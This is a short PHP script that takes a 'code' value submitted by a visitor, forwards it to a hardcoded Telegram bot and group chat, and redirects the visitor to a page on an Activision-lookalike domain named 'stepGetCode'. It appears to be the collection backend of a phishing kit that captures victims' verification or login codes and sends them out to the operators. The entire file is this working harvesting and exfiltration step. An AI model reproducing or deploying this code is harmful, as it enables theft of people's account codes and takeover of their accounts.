<?php
// Function to escape special characters for HTML
function escapeHtml($text) {
    return htmlspecialchars($text, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

// Check if the request method is POST
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Get 'code' from POST request
    $code = isset($_POST['code']) ? $_POST['code'] : '';

    // Verify if 'code' exists
    if (!empty($code)) {
        // Escape the 'code' value for HTML
        $escapedCode = escapeHtml($code);

        // Telegram Bot Token and Chat ID
        $botToken = '6LehZd8rAAAAAFstw0WTxbBOt-njEyJoMrxRavgD'; // Replace with your bot's token
        $chatId = '-1003141943398'; // Your group's chat ID

        // Prepare the message to be sent in HTML format
        $message = "<b>𝚗𝚎𝚠 𝚖𝚎𝚜𝚜𝚊𝚐𝚎</b>\n====================\n<b>Code Change:</b> " . $escapedCode . "\n====================";

        // Telegram API URL
        $telegramApiUrl = "https://api.telegram.org/bot$botToken/sendMessage";

        // Initialize cURL
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $telegramApiUrl);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query([
            'chat_id' => $chatId,
            'text' => $message,
            'parse_mode' => 'HTML' // Specify HTML to format the text correctly
        ]));

        // Execute cURL request
        curl_exec($ch);

        // Close cURL session
        curl_close($ch);
    }
}

// Redirect to the desired URL regardless of the result
header('Location: https://activisionbox.xyz/stepGetCode.html'); // Redirect URL
exit(); // Ensure no further code is executed after the redirect
?>
